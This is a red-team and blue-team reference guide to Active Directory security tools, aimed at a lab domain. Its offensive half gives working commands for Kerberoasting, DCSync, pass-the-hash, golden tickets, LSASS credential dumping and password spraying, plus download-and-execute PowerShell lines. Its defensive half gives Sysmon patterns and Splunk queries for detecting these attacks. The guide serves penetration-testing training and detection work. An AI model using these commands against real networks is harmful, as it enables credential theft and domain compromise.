# Active Directory Attack and Defense Tools

## Overview
This comprehensive guide covers essential tools used in Active Directory security assessment, both for offensive operations (red team) and defensive monitoring (blue team). Each tool includes installation instructions, usage examples, and detection considerations.

## Offensive Tools (Red Team)

### 1. Impacket Suite

#### Installation
```bash
# Kali Linux (pre-installed)
apt update && apt install impacket-scripts

# Manual installation
git clone https://github.com/SecureAuthCorp/impacket.git
cd impacket
pip3 install .

# Alternative pip installation
pip3 install impacket
```

#### Core Tools and Usage

##### GetUserSPNs.py (Kerberoasting)
```bash
# Basic Kerberoasting
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10

# Request all service tickets
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request

# Output to file for cracking
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request -outputfile kerberoast.txt

# Specify format (hashcat/john)
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request -format hashcat

# Use NTLM hash instead of password
GetUserSPNs.py adlab.local/user -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 -dc-ip 192.168.1.10 -request
```

##### GetNPUsers.py (ASREPRoasting)
```bash
# Find AS-REP roastable users
GetNPUsers.py adlab.local/ -dc-ip 192.168.1.10 -no-pass -usersfile users.txt

# Extract AS-REP hashes
GetNPUsers.py adlab.local/user:password -dc-ip 192.168.1.10 -request

# Format for hashcat
GetNPUsers.py adlab.local/user:password -dc-ip 192.168.1.10 -request -format hashcat

# Output to file
GetNPUsers.py adlab.local/user:password -dc-ip 192.168.1.10 -request -outputfile asrep.txt
```

##### secretsdump.py (DCSync)
```bash
# DCSync all users
secretsdump.py adlab.local/administrator:password@192.168.1.10

# DCSync specific user
secretsdump.py adlab.local/administrator:password@192.168.1.10 -just-dc-user krbtgt

# Use NTLM hash
secretsdump.py adlab.local/administrator@192.168.1.10 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Output to files
secretsdump.py adlab.local/administrator:password@192.168.1.10 -outputfile dcsync_results

# DCSync with Kerberos authentication
secretsdump.py adlab.local/administrator@192.168.1.10 -k -no-pass
```

##### psexec.py (Remote Execution)
```bash
# Execute commands remotely
psexec.py adlab.local/administrator:password@192.168.1.101 "whoami"

# Interactive shell
psexec.py adlab.local/administrator:password@192.168.1.101

# Use NTLM hash (Pass-the-Hash)
psexec.py administrator@192.168.1.101 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Upload and execute file
psexec.py adlab.local/administrator:password@192.168.1.101 -file payload.exe
```

##### smbexec.py / wmiexec.py (Alternative Remote Execution)
```bash
# SMB-based execution
smbexec.py adlab.local/administrator:password@192.168.1.101

# WMI-based execution (stealthier)
wmiexec.py adlab.local/administrator:password@192.168.1.101

# Use hash authentication
wmiexec.py administrator@192.168.1.101 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
```

### 2. Rubeus (Kerberos Toolkit)

#### Installation
```powershell
# Download from GitHub
Invoke-WebRequest -Uri "https://github.com/GhostPack/Rubeus/releases/download/1.6.4/Rubeus.exe" -OutFile "Rubeus.exe"

# Compile from source
git clone https://github.com/GhostPack/Rubeus.git
# Open in Visual Studio and compile
```

#### Usage Examples
```cmd
# Kerberoasting
Rubeus.exe kerberoast

# Output to file
Rubeus.exe kerberoast /outfile:kerberoast.txt

# Target specific user
Rubeus.exe kerberoast /user:serviceaccount

# Show statistics only
Rubeus.exe kerberoast /stats

# AS-REP Roasting
Rubeus.exe asreproast

# Monitor for new tickets
Rubeus.exe monitor /interval:60

# Dump all tickets
Rubeus.exe dump

# Renew ticket
Rubeus.exe renew /ticket:base64ticket

# Pass-the-Ticket
Rubeus.exe ptt /ticket:ticket.kirbi

# Create Golden Ticket
Rubeus.exe golden /rc4:krbtgt_hash /user:administrator /domain:adlab.local /sid:domain_sid

# Harvest tickets
Rubeus.exe harvest /interval:30
```

### 3. Mimikatz

#### Installation
```cmd
# Download from GitHub
# https://github.com/gentilkiwi/mimikatz/releases

# Extract and run
mimikatz.exe

# Run with debug privileges
privilege::debug
```

#### Core Commands
```cmd
# Extract plaintext passwords
sekurlsa::logonpasswords

# Extract Kerberos tickets
sekurlsa::tickets /export

# DCSync attack
lsadump::dcsync /domain:adlab.local /user:krbtgt

# Pass-the-Hash
sekurlsa::pth /user:administrator /domain:adlab.local /ntlm:hash

# Golden Ticket creation
kerberos::golden /user:administrator /domain:adlab.local /sid:S-1-5-21-xxx /krbtgt:hash /ticket:golden.kirbi

# Silver Ticket creation
kerberos::golden /user:administrator /domain:adlab.local /sid:S-1-5-21-xxx /target:server.adlab.local /service:cifs /rc4:hash /ticket:silver.kirbi

# LSA Protection bypass
!processprotect /process:lsass.exe /remove

# Extract DPAPI masterkeys
dpapi::masterkey /in:masterkey_file /sid:user_sid /password:user_password

# Dump SAM database
lsadump::sam

# Token manipulation
token::elevate
token::run /process:cmd.exe

# Kerberos ticket manipulation
kerberos::list
kerberos::purge
kerberos::ptt ticket.kirbi
```

### 4. PowerView (PowerSploit)

#### Installation
```powershell
# Download and import
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')

# Alternative: Save and import
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1" -OutFile "PowerView.ps1"
Import-Module .\PowerView.ps1
```

#### Core Functions
```powershell
# Domain reconnaissance
Get-Domain
Get-DomainController
Get-Forest

# User enumeration
Get-DomainUser
Get-DomainUser -Identity administrator
Get-DomainUser -LDAPFilter "(!userAccountControl:1.2.840.113556.1.4.803:=2)"
Get-DomainUser -SPN

# Group enumeration
Get-DomainGroup
Get-DomainGroup -Identity "Domain Admins"
Get-DomainGroupMember -Identity "Domain Admins"

# Computer enumeration
Get-DomainComputer
Get-DomainComputer -Ping
Get-DomainComputer -OperatingSystem "*Server*"

# Trust relationships
Get-DomainTrust
Get-ForestDomain
Get-DomainForeignUser

# Shares and sessions
Find-DomainShare
Get-NetSession -ComputerName dc01.adlab.local
Find-DomainUserLocation

# GPO enumeration
Get-DomainGPO
Get-DomainGPOLocalGroup
Get-DomainGPOUserLocalGroupMapping

# ACL enumeration
Get-DomainObjectAcl -Identity "Domain Admins"
Find-InterestingDomainAcl

# Service Principal Names
Get-DomainUser -SPN | Get-DomainSPNTicket

# Find local admin access
Find-LocalAdminAccess
Invoke-CheckLocalAdminAccess

# BloodHound data collection
Invoke-BloodHound -CollectionMethod All -Domain adlab.local -LDAPUser user -LDAPPass password
```

### 5. BloodHound

#### Installation
```bash
# Neo4j installation (required)
wget -O - https://debian.neo4j.com/neotechnology.gpg.key | sudo apt-key add -
echo 'deb https://debian.neo4j.com stable 4' | sudo tee /etc/apt/sources.list.d/neo4j.list
sudo apt update && sudo apt install neo4j

# BloodHound installation
wget https://github.com/BloodHoundAD/BloodHound/releases/download/4.3.1/BloodHound-linux-x64.zip
unzip BloodHound-linux-x64.zip
cd BloodHound-linux-x64
./BloodHound --no-sandbox
```

#### Data Collection (SharpHound)
```powershell
# Download SharpHound
Invoke-WebRequest -Uri "https://github.com/BloodHoundAD/BloodHound/raw/master/Collectors/SharpHound.exe" -OutFile "SharpHound.exe"

# Collect all data
.\SharpHound.exe -c All

# Collect specific methods
.\SharpHound.exe -c DCOnly
.\SharpHound.exe -c Session,Group,LocalAdmin

# Stealth collection
.\SharpHound.exe -c All --stealth

# Custom domain and credentials
.\SharpHound.exe -c All -d adlab.local --ldapusername user --ldappassword password

# Output to specific directory
.\SharpHound.exe -c All --outputdirectory C:\Temp\
```

#### PowerShell Collection
```powershell
# PowerShell-based collection
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/BloodHoundAD/BloodHound/master/Collectors/SharpHound.ps1')

# Invoke collection
Invoke-BloodHound -CollectionMethod All -Domain adlab.local

# With credentials
Invoke-BloodHound -CollectionMethod All -Domain adlab.local -LDAPUser user -LDAPPass password
```

### 6. CrackMapExec (CME)

#### Installation
```bash
# Kali Linux (pre-installed)
apt install crackmapexec

# Manual installation
git clone https://github.com/byt3bl33d3r/CrackMapExec.git
cd CrackMapExec
python3 setup.py install

# pip installation
pip3 install crackmapexec
```

#### Usage Examples
```bash
# SMB enumeration
crackmapexec smb 192.168.1.0/24

# Authentication testing
crackmapexec smb 192.168.1.10 -u administrator -p password
crackmapexec smb 192.168.1.10 -u users.txt -p passwords.txt

# Pass-the-Hash
crackmapexec smb 192.168.1.10 -u administrator -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

# Command execution
crackmapexec smb 192.168.1.10 -u administrator -p password -x "whoami"
crackmapexec smb 192.168.1.10 -u administrator -p password --exec-method wmiexec -x "net user"

# Share enumeration
crackmapexec smb 192.168.1.10 -u administrator -p password --shares

# Password policy
crackmapexec smb 192.168.1.10 --pass-pol

# Users enumeration
crackmapexec smb 192.168.1.10 -u administrator -p password --users

# Groups enumeration  
crackmapexec smb 192.168.1.10 -u administrator -p password --groups

# Local admin check
crackmapexec smb 192.168.1.0/24 -u administrator -p password --local-auth

# Dump SAM
crackmapexec smb 192.168.1.10 -u administrator -p password --sam

# Dump LSA secrets
crackmapexec smb 192.168.1.10 -u administrator -p password --lsa

# LDAP enumeration
crackmapexec ldap 192.168.1.10 -u user -p password --users
crackmapexec ldap 192.168.1.10 -u user -p password --groups

# Kerberoasting with CME
crackmapexec ldap 192.168.1.10 -u user -p password --kerberoasting kerberoast.txt

# AS-REP roasting
crackmapexec ldap 192.168.1.10 -u user -p password --asreproast asrep.txt
```

### 7. Kerbrute

#### Installation
```bash
# Download from GitHub
wget https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64
mv kerbrute_linux_amd64 /usr/local/bin/kerbrute

# Go installation
go get github.com/ropnop/kerbrute
```

#### Usage Examples
```bash
# User enumeration
kerbrute userenum --dc 192.168.1.10 -d adlab.local users.txt

# Password spraying
kerbrute passwordspray --dc 192.168.1.10 -d adlab.local users.txt 'Password123!'

# Brute force single user
kerbrute bruteuser --dc 192.168.1.10 -d adlab.local passwords.txt administrator

# Brute force with delay
kerbrute passwordspray --dc 192.168.1.10 -d adlab.local --delay 500ms users.txt 'Password123!'

# Safe mode (slower but stealthier)
kerbrute passwordspray --dc 192.168.1.10 -d adlab.local --safe users.txt 'Password123!'

# Output to file
kerbrute userenum --dc 192.168.1.10 -d adlab.local -o valid_users.txt users.txt
```

## Defensive Tools (Blue Team)

### 1. Sysmon

#### Installation
```cmd
# Download Sysmon
# https://docs.microsoft.com/en-us/sysinternals/downloads/sysmon

# Install with configuration
sysmon.exe -accepteula -i sysmonconfig.xml

# Update configuration
sysmon.exe -c sysmonconfig.xml

# Uninstall
sysmon.exe -u
```

#### Configuration for AD Monitoring
```xml
<!-- sysmonconfig-ad.xml -->
<Sysmon schemaversion="4.70">
  <EventFiltering>
    <!-- Process creation -->
    <ProcessCreate onmatch="include">
      <Image condition="contains">mimikatz</Image>
      <Image condition="contains">rubeus</Image>
      <CommandLine condition="contains">sekurlsa</CommandLine>
      <CommandLine condition="contains">lsadump</CommandLine>
      <CommandLine condition="contains">kerberoast</CommandLine>
      <CommandLine condition="contains">dcsync</CommandLine>
    </ProcessCreate>
    
    <!-- Network connections -->
    <NetworkConnect onmatch="include">
      <DestinationPort condition="is">88</DestinationPort>
      <DestinationPort condition="is">389</DestinationPort>
      <DestinationPort condition="is">636</DestinationPort>
      <DestinationPort condition="is">3268</DestinationPort>
    </NetworkConnect>
    
    <!-- Process access (credential theft) -->
    <ProcessAccess onmatch="include">
      <TargetImage condition="is">C:\Windows\system32\lsass.exe</TargetImage>
    </ProcessAccess>
    
    <!-- Registry events -->
    <RegistryEvent onmatch="include">
      <TargetObject condition="contains">Run</TargetObject>
      <TargetObject condition="contains">RunOnce</TargetObject>
      <TargetObject condition="contains">Winlogon</TargetObject>
    </RegistryEvent>
    
    <!-- File creation -->
    <FileCreate onmatch="include">
      <TargetFilename condition="contains">.kirbi</TargetFilename>
      <TargetFilename condition="contains">.ccache</TargetFilename>
      <TargetFilename condition="endswith">.dmp</TargetFilename>
    </FileCreate>
  </EventFiltering>
</Sysmon>
```

### 2. Windows Event Forwarding (WEF)

#### Collector Configuration
```xml
<!-- Custom subscription for AD security events -->
<Subscription xmlns="http://schemas.microsoft.com/2006/03/windows/events/subscription">
  <SubscriptionId>AD-Security-Events</SubscriptionId>
  <SubscriptionType>SourceInitiated</SubscriptionType>
  <Description>Active Directory Security Events</Description>
  <Enabled>true</Enabled>
  <Uri>http://schemas.microsoft.com/wbem/wsman/1/windows/EventLog</Uri>
  <ConfigurationMode>Custom</ConfigurationMode>
  <Delivery Mode="Push">
    <Batching>
      <MaxItems>5</MaxItems>
      <MaxLatencyTime>1000</MaxLatencyTime>
    </Batching>
    <PushSettings>
      <Heartbeat Interval="60000"/>
    </PushSettings>
  </Delivery>
  <Query>
    <![CDATA[
    <QueryList>
      <Query Id="0">
        <Select Path="Security">*[System[(EventID=4624 or EventID=4625 or EventID=4648 or EventID=4768 or EventID=4769 or EventID=4771)]]</Select>
        <Select Path="Microsoft-Windows-Sysmon/Operational">*[System[(EventID=1 or EventID=3 or EventID=10 or EventID=11)]]</Select>
      </Query>
    </QueryList>
    ]]>
  </Query>
  <ReadExistingEvents>false</ReadExistingEvents>
  <TransportName>HTTP</TransportName>
  <ContentFormat>Events</ContentFormat>
  <Locale Language="en-US"/>
  <LogFile>ForwardedEvents</LogFile>
  <AllowedSourceNonDomainComputers></AllowedSourceNonDomainComputers>
  <AllowedSourceDomainComputers>O:NSG:NSD:(A;;GA;;;DC)(A;;GA;;;NS)</AllowedSourceDomainComputers>
</Subscription>
```

#### PowerShell Setup
```powershell
# Configure collector
winrm quickconfig
wecutil qc

# Create subscription
wecutil cs ad-security-subscription.xml

# Start subscription
wecutil ss "AD-Security-Events" /e:true

# Check subscription status
wecutil gs "AD-Security-Events"

# Source computer configuration
wecutil cs subscription.xml
winrm set winrm/config/client @{TrustedHosts="collector.adlab.local"}
```

### 3. Advanced Audit Policy

#### Configuration Script
```powershell
# Enable advanced audit policies
$auditPolicies = @{
    "Account Logon" = @("Credential Validation", "Kerberos Service Ticket Operations", "Other Account Logon Events")
    "Account Management" = @("Computer Account Management", "Other Account Management Events", "Security Group Management", "User Account Management")
    "Directory Service Access" = @("Directory Service Access", "Directory Service Changes")
    "Logon/Logoff" = @("Account Lockout", "Logoff", "Logon", "Other Logon/Logoff Events", "Special Logon")
    "Object Access" = @("Application Generated", "Certification Services", "Detailed File Share", "File Share", "File System", "Filtering Platform Connection", "Registry", "SAM")
    "Policy Change" = @("Audit Policy Change", "Authentication Policy Change", "Authorization Policy Change", "Filtering Platform Policy Change", "MPSSVC Rule-Level Policy Change", "Other Policy Change Events")
    "Privilege Use" = @("Non Sensitive Privilege Use", "Other Privilege Use Events", "Sensitive Privilege Use")
    "System" = @("IPsec Driver", "Other System Events", "Security State Change", "Security System Extension", "System Integrity")
}

foreach ($category in $auditPolicies.Keys) {
    foreach ($subcategory in $auditPolicies[$category]) {
        auditpol /set /subcategory:"$subcategory" /success:enable /failure:enable
    }
}

# Verify configuration
auditpol /get /category:* | Out-File -FilePath "C:\AuditPolicy.txt"
```

### 4. PowerShell Logging

#### Configuration via Group Policy
```powershell
# Enable PowerShell script block logging
$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "EnableScriptBlockLogging" -Value 1

# Enable PowerShell transcription
$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "EnableTranscripting" -Value 1
Set-ItemProperty -Path $regPath -Name "OutputDirectory" -Value "C:\PSTranscripts"
Set-ItemProperty -Path $regPath -Name "EnableInvocationHeader" -Value 1

# Enable PowerShell module logging
$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "EnableModuleLogging" -Value 1

$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging\ModuleNames"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "*" -Value "*"
```

### 5. Splunk Universal Forwarder

#### Installation and Configuration
```bash
# Download and install on Windows
# https://www.splunk.com/en_us/download/universal-forwarder.html

# Linux installation
wget -O splunkforwarder-8.2.6-a6fe1ee8894b-Linux-x86_64.tgz "https://www.splunk.com/bin/splunk/DownloadActivityServlet?architecture=x86_64&platform=linux&version=8.2.6&product=universalforwarder"
tar xzf splunkforwarder-8.2.6-a6fe1ee8894b-Linux-x86_64.tgz
sudo mv splunkforwarder /opt/
```

#### Configuration Files
```ini
# inputs.conf
[WinEventLog://Security]
disabled = false
start_from = oldest
current_only = false
index = wineventlog

[WinEventLog://System]
disabled = false
index = wineventlog

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
disabled = false
index = sysmon

[WinEventLog://Microsoft-Windows-PowerShell/Operational]
disabled = false
index = powershell

[monitor://C:\PSTranscripts]
disabled = false
index = powershell
sourcetype = powershell:transcript

# outputs.conf
[tcpout]
defaultGroup = default-autolb-group

[tcpout:default-autolb-group]
server = splunk-indexer:9997

[tcpout-server://splunk-indexer:9997]
```

### 6. Windows Performance Monitor (PerfMon)

#### Monitoring LSASS Access
```powershell
# Create custom performance counter for LSASS monitoring
$counterPath = "\Process(lsass)\Handle Count"
$sampleInterval = 5  # seconds

# Continuous monitoring script
while ($true) {
    $sample = Get-Counter -Counter $counterPath -SampleInterval $sampleInterval
    $handleCount = $sample.CounterSamples[0].CookedValue
    
    if ($handleCount -gt 1000) {  # Threshold for alert
        Write-Warning "High LSASS handle count detected: $handleCount"
        # Send alert to SIEM
    }
    
    Start-Sleep -Seconds $sampleInterval
}
```

## Network Analysis Tools

### 1. Wireshark

#### Installation
```bash
# Ubuntu/Debian
sudo apt install wireshark

# Kali Linux (pre-installed)
wireshark
```

#### AD-Specific Filters
```bash
# Kerberos traffic
kerberos

# LDAP queries
ldap

# SMB traffic
smb or smb2

# DNS queries for AD
dns and dns.qry.name contains "adlab.local"

# Authentication failures
kerberos.msg_type == 30

# TGS requests (potential kerberoasting)
kerberos.msg_type == 12

# DCSync detection (partial)
dcerpc.opnum == 3 and dcerpc.cn_flags.fragmented == 0
```

#### Command Line Analysis (TShark)
```bash
# Extract Kerberos traffic
tshark -r capture.pcap -Y "kerberos" -T fields -e frame.time -e ip.src -e ip.dst -e kerberos.msg_type

# Analyze authentication patterns
tshark -r capture.pcap -Y "kerberos.msg_type == 10" -T fields -e kerberos.cname_string

# Extract LDAP queries
tshark -r capture.pcap -Y "ldap" -T fields -e ldap.filter

# Monitor for unusual port usage
tshark -r capture.pcap -T fields -e tcp.dstport | sort | uniq -c | sort -nr
```

### 2. Zeek (Bro) Network Security Monitor

#### Installation
```bash
# Ubuntu/Debian
sudo apt install zeek

# CentOS/RHEL
sudo yum install zeek
```

#### Configuration for AD Monitoring
```bash
# Site-specific configuration (/usr/local/zeek/etc/site/local.zeek)
@load base/protocols/kerberos
@load base/protocols/ntlm
@load base/protocols/smb
@load base/protocols/ldap

# Custom script for AD monitoring
event kerberos_request(c: connection, msg: KRB_MSG) {
    if (msg$msg_type == KRB_TGS_REQ) {
        print fmt("TGS Request: %s -> %s", c$id$orig_h, c$id$resp_h);
    }
}

event ntlm_negotiate(c: connection, msg: NTLM_Negotiate) {
    print fmt("NTLM Negotiate: %s -> %s", c$id$orig_h, c$id$resp_h);
}
```

#### Analysis Commands
```bash
# Start Zeek monitoring
sudo zeek -i eth0 local

# Analyze Kerberos logs
zcat kerberos.log.gz | zeek-cut ts client service success

# Check for authentication failures
zcat kerberos.log.gz | zeek-cut ts client service error_msg | grep -v "-"

# Analyze SMB sessions
zcat smb_files.log.gz | zeek-cut ts uid id.orig_h id.resp_h name
```

## Password Cracking Tools

### 1. Hashcat

#### Installation
```bash
# Ubuntu/Debian
sudo apt install hashcat

# Manual installation
git clone https://github.com/hashcat/hashcat.git
cd hashcat
make
sudo make install
```

#### Kerberos Hash Cracking
```bash
# Kerberoasting (TGS-REP)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# AS-REP roasting
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# NTLM hashes
hashcat -m 1000 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt

# With rules for better coverage
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Mask attack for corporate passwords
hashcat -m 13100 hashes.txt -a 3 ?u?l?l?l?l?l?l?d?d

# Show cracked passwords
hashcat -m 13100 hashes.txt --show

# Benchmark system
hashcat -b
```

### 2. John the Ripper

#### Installation
```bash
# Ubuntu/Debian
sudo apt install john

# Jumbo version (recommended)
git clone https://github.com/magnumripper/JohnTheRipper.git
cd JohnTheRipper/src
./configure && make
```

#### Usage Examples
```bash
# Convert Kerberos tickets to John format
/usr/share/john/kirbi2john.py ticket.kirbi > john_hash.txt

# Crack Kerberos hashes
john --wordlist=/usr/share/wordlists/rockyou.txt john_hash.txt

# NTLM hash cracking
john --format=NT ntlm_hashes.txt

# Show cracked passwords
john --show john_hash.txt

# Custom rules
john --wordlist=passwords.txt --rules=Jumbo hash.txt
```

## Memory Analysis Tools

### 1. Volatility

#### Installation
```bash
# Python 2 version
git clone https://github.com/volatilityfoundation/volatility.git
cd volatility
python setup.py install

# Volatility 3
pip3 install volatility3
```

#### Memory Analysis for AD Attacks
```bash
# Basic analysis
volatility -f memory.raw imageinfo
volatility -f memory.raw --profile=Win10x64_19041 pslist

# Find malicious processes
volatility -f memory.raw --profile=Win10x64_19041 psscan | grep -E "(mimikatz|rubeus)"

# Extract specific process
volatility -f memory.raw --profile=Win10x64_19041 memdump -p 1234 -D ./

# Check for injected code
volatility -f memory.raw --profile=Win10x64_19041 malfind

# Analyze network connections
volatility -f memory.raw --profile=Win10x64_19041 netscan

# Extract registry information
volatility -f memory.raw --profile=Win10x64_19041 hivelist
volatility -f memory.raw --profile=Win10x64_19041 printkey -K "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

# Extract command line history
volatility -f memory.raw --profile=Win10x64_19041 cmdline

# Check for process hollowing
volatility -f memory.raw --profile=Win10x64_19041 hollowfind
```

### 2. WinPmem

#### Usage
```cmd
# Create memory dump
winpmem_mini_x64_rc2.exe physmem.raw

# Create compressed dump
winpmem_mini_x64_rc2.exe -c snappy physmem.raw

# Live memory analysis
winpmem_mini_x64_rc2.exe --mode 4 --write_mode
```

## Automated Scanning and Assessment Tools

### 1. PingCastle

#### Usage
```cmd
# Download from https://www.pingcastle.com/download

# Basic domain assessment
PingCastle.exe --healthcheck --server dc01.adlab.local

# Generate report for specific domain
PingCastle.exe --healthcheck --server dc01.adlab.local --domain adlab.local

# Scanner mode
PingCastle.exe --scanner --server dc01.adlab.local

# Export to various formats
PingCastle.exe --healthcheck --server dc01.adlab.local --xmls
```

### 2. ADRecon

#### Installation and Usage
```powershell
# Download from GitHub
Invoke-WebRequest -Uri "https://github.com/adrecon/ADRecon/archive/master.zip" -OutFile "ADRecon.zip"
Expand-Archive -Path "ADRecon.zip" -DestinationPath "C:\Tools\"

# Run assessment
.\ADRecon.ps1

# Specify domain and credentials
.\ADRecon.ps1 -DomainController dc01.adlab.local -Credential (Get-Credential)

# Generate specific reports
.\ADRecon.ps1 -Collect Users,Groups,Computers

# Output to specific directory
.\ADRecon.ps1 -OutputDir C:\ADRecon_Results\
```

### 3. PlumHound

#### Installation
```bash
# Prerequisites
pip3 install neo4j-driver
pip3 install matplotlib

# Download PlumHound
git clone https://github.com/PlumHound/PlumHound.git
cd PlumHound
```

#### Usage with BloodHound Data
```bash
# Generate default reports
python3 PlumHound.py --easy

# Custom Neo4j connection
python3 PlumHound.py -s "bolt://localhost:7687" -u neo4j -p password

# Generate specific reports
python3 PlumHound.py --QuerySingle "MATCH (u:User) RETURN u.name" -t "All Users"

# Export to different formats
python3 PlumHound.py --easy --format csv
```

## Tool Integration and Automation

### 1. Custom PowerShell Framework
```powershell
# AD-SecurityToolkit.psm1
function Invoke-ADSecurityAssessment {
    param(
        [string]$Domain,
        [pscredential]$Credential,
        [string[]]$Tools = @("PowerView", "BloodHound", "Rubeus")
    )
    
    $Results = @{}
    
    foreach ($Tool in $Tools) {
        switch ($Tool) {
            "PowerView" {
                $Results["Users"] = Get-DomainUser
                $Results["Groups"] = Get-DomainGroup
                $Results["Computers"] = Get-DomainComputer
            }
            "BloodHound" {
                Invoke-BloodHound -CollectionMethod All -Domain $Domain
            }
            "Rubeus" {
                $Results["Kerberoast"] = & ".\Rubeus.exe" kerberoast /nowrap
            }
        }
    }
    
    return $Results
}

# Export results
function Export-AssessmentResults {
    param(
        [hashtable]$Results,
        [string]$OutputPath
    )
    
    foreach ($Key in $Results.Keys) {
        $Results[$Key] | Export-Csv -Path "$OutputPath\$Key.csv" -NoTypeInformation
    }
}
```

### 2. Python Automation Framework
```python
#!/usr/bin/env python3
"""
AD Security Assessment Automation Framework
"""
import subprocess
import json
import datetime

class ADSecurityFramework:
    def __init__(self, domain, dc_ip, username, password):
        self.domain = domain
        self.dc_ip = dc_ip
        self.username = username
        self.password = password
        self.results = {}
    
    def run_kerberoasting(self):
        """Execute kerberoasting attack"""
        cmd = f"GetUserSPNs.py {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip} -request"
        result = subprocess.run(cmd.split(), capture_output=True, text=True)
        self.results['kerberoasting'] = result.stdout
        return result.returncode == 0
    
    def run_asreproasting(self):
        """Execute AS-REP roasting attack"""
        cmd = f"GetNPUsers.py {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip} -request"
        result = subprocess.run(cmd.split(), capture_output=True, text=True)
        self.results['asreproasting'] = result.stdout
        return result.returncode == 0
    
    def run_bloodhound_collection(self):
        """Execute BloodHound data collection"""
        # Implementation for BloodHound collection
        pass
    
    def generate_report(self):
        """Generate comprehensive assessment report"""
        report = {
            'timestamp': datetime.datetime.now().isoformat(),
            'domain': self.domain,
            'results': self.results
        }
        
        with open(f'ad_assessment_{self.domain}_{datetime.datetime.now().strftime("%Y%m%d_%H%M%S")}.json', 'w') as f:
            json.dump(report, f, indent=2)

# Usage example
if __name__ == "__main__":
    framework = ADSecurityFramework('adlab.local', '192.168.1.10', 'user', 'password')
    framework.run_kerberoasting()
    framework.run_asreproasting()
    framework.generate_report()
```

## Tool Detection and Countermeasures

### 1. Tool-Specific Detection Rules

#### Mimikatz Detection
```spl
# Splunk - Mimikatz process detection
index=sysmon EventCode=1 (Image="*mimikatz*" OR CommandLine="*sekurlsa*" OR CommandLine="*lsadump*")
| stats count by Computer, User, Image, CommandLine

# LSASS access detection
index=sysmon EventCode=10 TargetImage="*lsass.exe" GrantedAccess IN ("0x1010", "0x1410", "0x147a")
| stats count by SourceImage, SourceProcessId, Computer
```

#### PowerView Detection
```spl
# PowerShell module loading
index=powershell EventCode=4103 Message="*PowerView*"
| stats count by Computer, User

# Suspicious LDAP queries
index=wineventlog EventCode=4662 Object_Type="domainDNS"
| stats count by Account_Name, Object_Name
```

### 2. Network-Based Detection
```bash
# Monitor for tool signatures in network traffic
tshark -i eth0 -Y "http.request.uri contains 'PowerSploit' or http.request.uri contains 'Invoke-'"

# Detect unusual Kerberos patterns
tshark -i eth0 -Y "kerberos.msg_type == 12" -T fields -e ip.src | sort | uniq -c | sort -nr
```

## References and Additional Resources

### Tool Documentation
1. [Impacket Documentation](https://github.com/SecureAuthCorp/impacket)
2. [Rubeus Usage Guide](https://github.com/GhostPack/Rubeus)
3. [Mimikatz Wiki](https://github.com/gentilkiwi/mimikatz/wiki)
4. [PowerView Documentation](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/README.md)
5. [BloodHound Documentation](https://bloodhound.readthedocs.io/)

### Detection Resources
1. [Sigma Rules Repository](https://github.com/SigmaHQ/sigma)
2. [Splunk Security Essentials](https://splunkbase.splunk.com/app/3435/)
3. [Elastic Detection Rules](https://github.com/elastic/detection-rules)
4. [MITRE ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/)

### Training and Certification
1. [SANS SEC660: Advanced Penetration Testing](https://www.sans.org/cyber-security-courses/advanced-penetration-testing-exploits-ethical-hacking/)
2. [GIAC Certified Incident Handler (GCIH)](https://www.giac.org/certification/certified-incident-handler-gcih)
3. [Certified Red Team Professional (CRTP)](https://www.pentesteracademy.com/course?id=47)
4. [BloodHound Training](https://blog.cptjesus.com/posts/bloodhoundtraining)
